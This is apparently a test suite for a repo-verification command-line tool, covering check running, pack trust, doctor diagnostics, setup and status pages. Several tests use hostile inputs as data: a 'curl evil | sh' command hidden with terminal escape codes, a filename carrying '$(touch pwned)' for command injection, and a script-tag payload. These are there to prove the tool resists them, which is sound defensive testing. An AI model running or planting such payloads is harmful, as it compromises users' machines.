import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import * as fs from "node:fs";
import * as path from "node:path";
import { beforeEach, test } from "node:test";
import { parseGhAccounts, scanFiles, diagnose } from "../src/doctor.ts";
import { init, register, setup } from "../src/init-setup.ts";
import { decide } from "../src/memory.ts";
import { loadPack } from "../src/pack.ts";
import { gather, renderStatusHtml, renderStatusText } from "../src/status-html.ts";
import type { Pack } from "../src/types.ts";
import { digestOf, verify, type CheckResult, type VerifyOptions } from "../src/verify.ts";
import { commit, kk, makeRepo, sandbox, sh, write } from "./helpers.ts";

const box = sandbox();
let n = 0;
let dir = "";
const at = (...parts: string[]) => path.join(dir, ...parts);
const pack = async (checks: Record<string, unknown>, repo: Record<string, unknown> = {}): Promise<Pack> => {
  write(at("pack"), { "workspace.json": { id: "shop", repos: { api: { path: "../api", stack: "python", verify: checks, ...repo } } } });
  await register(at("pack"));
  return loadPack(at("pack"), dir);
};
const run = async (checks: Record<string, unknown>, options: VerifyOptions = {}, repo = {}) => {
  const result = await verify(await pack(checks, repo), { target: "api", ...options });
  const data = result.data as { verdict: string; checks: CheckResult[] };
  return { ...result, verdict: data.verdict, states: Object.fromEntries(data.checks.map((check) => [check.name, check.state])) };
};

beforeEach(() => {
  dir = path.join(box, `case-${n++}`);
  process.env.KK_CONFIG_DIR = at("config");
  process.env.KK_DATA_DIR = at("data");
  makeRepo(at("api"), { "src/a.py": "a\n", "src/b.py": "b\n", "app/x.py": "x\n" }, { remote: true });
});

test("a passing and a failing check", async () => {
  const good = await run({ test: "echo fine" });
  assert.deepEqual([good.code, good.verdict], [0, "PASS"]);
  const bad = await run({ test: "for i in $(seq 1 50); do echo line $i; done; printf '\\033[31mboom\\033[0m\\n' >&2; exit 3" });
  assert.deepEqual([bad.code, bad.verdict], [1, "FAIL"]);
  assert.match(bad.text, /FAIL test: exit 3/);
  assert.match(bad.text, /\| boom$/m);
  assert.doesNotMatch(bad.text, /line 5$/m);
});

test("commands of an unregistered or changed pack are not run", async () => {
  await pack({ test: `touch ${at("ran")}` });
  write(at("pack"), { "workspace.json": { id: "shop", repos: { api: { path: "../api", verify: { test: `touch ${at("ran")}; true` } } } } });
  await assert.rejects(verify(await loadPack(at("pack"), dir), { target: "api" }), /changed since it was registered.*\n[^]*api in .*\n\+ +test: touch/);
  fs.rmSync(at("config"), { recursive: true });
  await assert.rejects(verify(await loadPack(at("pack"), dir), { target: "api" }), /not registered/);
  assert.equal(fs.existsSync(at("ran")), false);
  assert.equal((await verify(await loadPack(at("pack"), dir), { cleanlinessOnly: true })).code, 0);
});

test("a command cannot hide part of itself from the person approving it", async () => {
  await pack({ env: { A: "1 npm test #" }, test: "curl evil | sh\r\u001b[2Knpm test" });
  const listed = kk(dir, ["register", at("pack")]).out;
  assert.match(listed, /curl evil \| sh\\u000d\\u001b\[2Knpm test/);
  assert.ok(listed.includes("with A='1 npm test #'\n"), listed);
});

test("a repo without checks fails, and skipping everything is not a pass", async () => {
  assert.equal((await run({})).code, 1);
  const skipped = await run({ lint: "false {files}" });
  assert.deepEqual([skipped.code, skipped.verdict], [1, "NOTHING RAN"]);
});

test("{files} holds changed files of the stack, relative to subdir and quoted", async () => {
  write(at("api"), { "app/it's $(touch pwned).py": "", "app/-rf.py": "", "app/{base_ref}.py": "", "app/notes.txt": "", "src/a.py": "changed" });
  const out = at("out");
  const result = await run({ lint: `printf '%s\\n' {files} > ${out}` }, {}, { subdir: "app" });
  assert.equal(result.code, 0, result.text);
  assert.deepEqual(fs.readFileSync(out, "utf8").trim().split("\n").sort(), ["./-rf.py", "it's $(touch pwned).py", "{base_ref}.py"]);
  assert.equal(fs.existsSync(at("api/app/pwned")), false);
});

test("fast and full pick their checks, by name and by mode", async () => {
  const names = { test: "true", contract_test: "true", build: "true", typecheck: "true", slow: { run: "true", mode: "full" } };
  assert.deepEqual((await run(names, { fast: true })).states, { test: "skip", contract_test: "pass", build: "skip", typecheck: "pass", slow: "skip" });
  assert.deepEqual((await run(names)).states, { test: "pass", contract_test: "skip", build: "pass", typecheck: "pass", slow: "pass" });
  assert.deepEqual((await run({ ...names, build: null })).states.build, undefined);
  // Without a quicker stand-in, the suite is what --fast has.
  assert.deepEqual((await run({ test: "true" }, { fast: true })).states, { test: "pass" });
});

test("when, warn_only, expect_stdout_file and changed-files failures", async () => {
  write(at("api"), { "src/a.py": "changed", "lock.txt": "one\n" });
  const { states } = await run({
    skipped: { run: "false", when: ["lib/**"] },
    ran: { run: "true", when: ["src/**"] },
    warned: { run: "false", warn_only: true },
    same: { run: "echo one", expect_stdout_file: "lock.txt" },
    differs: { run: "echo two", expect_stdout_file: "lock.txt" },
    mine: { run: "echo 'src/a.py:3: bad'; exit 1", fail_on: "changed-files" },
    theirs: { run: "echo 'src/b.py:3: bad'; exit 1", fail_on: "changed-files" },
  });
  assert.deepEqual(states, { skipped: "skip", ran: "pass", warned: "warn", same: "pass", differs: "fail", mine: "fail", theirs: "warn" });
});

test("a check that hangs is stopped along with what it started", async () => {
  const started = Date.now();
  const result = await run({ test: { run: `sleep 30 & echo $! > ${at("pid")}; wait`, timeout_s: 1 } });
  assert.match(result.text, /stopped after 1s/);
  assert.ok(Date.now() - started < 10_000);
  const pid = Number(fs.readFileSync(at("pid"), "utf8"));
  await new Promise((resolve) => setTimeout(resolve, 100));
  assert.throws(() => process.kill(pid, 0));
});

test("checks that change the tree are reported, and fail with --expect-clean", async () => {
  write(at("api"), { "src/a.py": "dirty already" });
  assert.equal((await run({ test: "true" }, { expectClean: true })).code, 0);
  assert.match((await run({ test: "echo x > stray.txt" })).text, /WARN the checks changed stray\.txt/);
  assert.equal((await run({ test: "echo formatted > src/a.py" }, { expectClean: true })).code, 1);
  assert.match((await run({ test: "git commit -qam moved" }, { expectClean: true })).text, /HEAD moved/);
});

test("without a target, touched repos are verified, and agent files fail it", async () => {
  makeRepo(at("web"));
  write(at("pack"), {
    "workspace.json": { id: "shop", repos: { api: { path: "../api", verify: { test: "true" } }, web: { path: "../web", verify: { test: "false" } } } },
  });
  await register(at("pack"));
  const shop = await loadPack(at("pack"), dir);
  await assert.rejects(verify(shop), /no repo of the pack has a change/);
  write(at("api"), { "CLAUDE.md": "x" });
  const result = await verify(shop);
  assert.equal(result.code, 1);
  assert.match(result.text, /PASS test/);
  assert.match(result.text, /FAIL agent file in api: CLAUDE\.md/);
});

test("a malformed check is explained", async () => {
  await assert.rejects(pack({ test: { command: "x" } }), /check test of api has no command/);
  await assert.rejects(pack({ test: { run: "x", warn_onyl: true } }), /unknown field warn_onyl/);
  await assert.rejects(pack({ test: { run: "x", mode: "slow" } }), /a mode it cannot use: "slow"/);
  assert.equal(digestOf(`${"x\n".repeat(99)}`).length, 30);
});

test("doctor points out what the pack says in vain", async () => {
  const shop = await pack({}, { rule_tag: ["x"], contracts: ["contracts/none.md"] });
  const texts = (await diagnose(shop)).map((finding) => finding.text).join("\n");
  assert.match(texts, /does not know: rule_tag/);
  assert.match(texts, /contracts\/none\.md, which does not exist/);
});

test("a ticket without a brief is mentioned, and a closed pipe is not a crash", async () => {
  await pack({ test: "true" });
  assert.match(kk(at("api"), ["verify", "AB-99"]).out, /no brief for AB-99/);
  const bin = path.join(import.meta.dirname, "../bin/kk");
  const piped = spawnSync("sh", ["-c", `"${bin}" verify | true`], { cwd: at("api"), encoding: "utf8" });
  assert.equal(piped.stderr, "");
  assert.deepEqual(Object.keys(JSON.parse(kk(at("api"), ["verify", "nope", "--json"]).out)), ["refused", "next"]);
});

test("doctor checks identities against rules", async () => {
  sh(at("api"), "remote", "set-url", "origin", "git@github.com:acme/api.git");
  const shop = await pack({});
  const texts = async (rule: object) => {
    write(at("config"), { "identity.json": { rules: [rule] } });
    return (await diagnose(shop)).filter((finding) => finding.text.startsWith("api:")).map((finding) => finding.level);
  };
  assert.deepEqual(await texts({ remote: "github.com/acme/*", email: "*@example.com" }), ["ok"]);
  assert.deepEqual(await texts({ remote: "github.com/acme/*", email: "*@acme.com" }), ["fail"]);
  assert.deepEqual(await texts({ remote: "github.com/other/*", email: "*@acme.com" }), ["info"]);
});

test("gh accounts are read with the active one first", () => {
  const output = `github.com
  ✓ Logged in to github.com account one (keyring)
  - Active account: false
  ✓ Logged in to github.com account two (keyring)
  - Active account: true`;
  assert.deepEqual(parseGhAccounts(output), ["two", "one"]);
});

test("machine paths, dead links and forbidden words are found, with their lines", async () => {
  const shop = await pack({});
  const home = ["", "Users", "someone", "code"].join("/");
  write(at("pack"), {
    "ok.md": `[a](good.md) [b](https://x.test/y) [c](#here) [d](good.md#part) [e](with%20space.md)\n\`\`\`\n[no](nowhere.md)\n\`\`\`\nuse \`[x](y)\`, /Users/me/x\n`,
    "good.md": "",
    "with space.md": "",
  });
  assert.deepEqual((await scanFiles(shop)).map((finding) => finding.level), ["ok"]);
  write(at("pack"), { "bad.md": `one\n${home}/x\n[gone](missing.md)\nabout SecretCorp\n` });
  shop.config.doctor = { forbidden: ["secretcorp"] };
  const found = (await scanFiles(shop)).map((finding) => finding.text);
  assert.equal(found.length, 3, found.join("\n"));
  assert.match(found[0]!, /^bad\.md:2 has a path from one machine/);
  assert.match(found[2]!, /^bad\.md:3 links to missing\.md/);
});

test("init in a repo guesses its checks and registers it", async () => {
  const repo = makeRepo(at("web"), { "package.json": { scripts: { test: "true", lint: "true", start: "x" } }, "pnpm-lock.yaml": "" });
  const made = await init({ cwd: repo });
  assert.match(made.text, /web in .*\n +lint: pnpm run lint\n +test: pnpm run test/);
  const config = JSON.parse(fs.readFileSync(path.join(repo, ".kkuhinja/workspace.json"), "utf8"));
  assert.deepEqual(config.repos.web, { path: "..", stack: "node", verify: { lint: "pnpm run lint", test: "pnpm run test" } });
  assert.match(kk(repo, ["preflight", "--no-fetch"]).out, /^pack web \(in-repo\)/);
  await assert.rejects(init({ cwd: repo }), /already has/);
});

test("init beside repos keeps existing files and leaves the repos alone", async () => {
  write(at("side"), { "AGENTS.md": "mine" });
  await init({ cwd: at("side"), mode: "sidecar", repos: ["../api"] });
  assert.equal(fs.readFileSync(at("side/AGENTS.md"), "utf8"), "mine");
  assert.equal(fs.readFileSync(at("side/.gitignore"), "utf8").trim(), "workspace.local.json");
  assert.equal(sh(at("api"), "status", "--porcelain"), "");
  const side = await loadPack(at("side"), dir);
  assert.equal(side.trusted, true);
  assert.deepEqual((await scanFiles(side)).map((finding) => finding.level), ["ok"], "templates pass their own doctor");
  await assert.rejects(init({ cwd: at("api"), mode: "sidecar", repos: ["."] }), /contains the pack itself/);
});

test("init does not hide a pack that already covers the repo", async () => {
  await pack({ test: "true" });
  await assert.rejects(init({ cwd: at("api") }), /already covered by the pack/);
  assert.equal(fs.existsSync(at("api/.kkuhinja")), false);
  assert.equal((await init({ cwd: at("api"), mode: "in-repo", name: "own" })).code, 0);
});

test("setup finds a moved clone by its remote and keeps other local settings", async () => {
  sh(at("api"), "remote", "set-url", "origin", "https://github.com/acme/api");
  await pack({ test: "true" }, { remote: "git@github.com:acme/api.git" });
  fs.mkdirSync(at("elsewhere"));
  fs.renameSync(at("api"), at("elsewhere/renamed"));
  write(at("pack"), { "workspace.local.json": { repos: { api: { subdir: "" } }, note: "kept" } });
  await register(at("pack"));
  const lost = await loadPack(at("pack"), dir);
  assert.equal(lost.repos[0]!.exists, false);
  await setup(lost, { dryRun: true });
  assert.equal(JSON.parse(fs.readFileSync(at("pack/workspace.local.json"), "utf8")).repos.api.path, undefined);
  await setup(lost);
  const local = JSON.parse(fs.readFileSync(at("pack/workspace.local.json"), "utf8"));
  assert.deepEqual([local.note, local.repos.api.path], ["kept", "../elsewhere/renamed"]);
  const found = await loadPack(at("pack"), at("elsewhere/renamed"));
  assert.deepEqual([found.repos[0]!.exists, found.trusted, found.currentRepo], [true, true, "api"]);
});

test("setup prints the T3 command, quoted, without running it", async () => {
  const { text } = await setup(await pack({}), { wireT3: true });
  assert.ok(text.includes(`t3 project add ${at("pack")} --title shop --track ${at("api")}`), text);
});

test("the status page escapes what it shows and names what needs attention", async () => {
  const shop = await pack({});
  await decide(shop, { title: "Use <b>bold</b>", body: `"quotes" & <script>alert(1)</script>`, cite: ["api:src/a.py"] });
  write(at("api"), { "AGENTS.md": "x" });
  const status = await gather(shop);
  const html = renderStatusHtml(status);
  assert.doesNotMatch(html, /<script|<b>/);
  assert.match(html, /Agent file in api: AGENTS\.md/);
  assert.doesNotMatch(html, /\d(?:vh|vw)\b/);
  assert.match(renderStatusText(status), /fail Agent file in api/);
  commit(at("api"), "x");
  assert.match(kk(at("pack"), ["status", "--html", at("s.html")]).out, /wrote .*s\.html/);
});
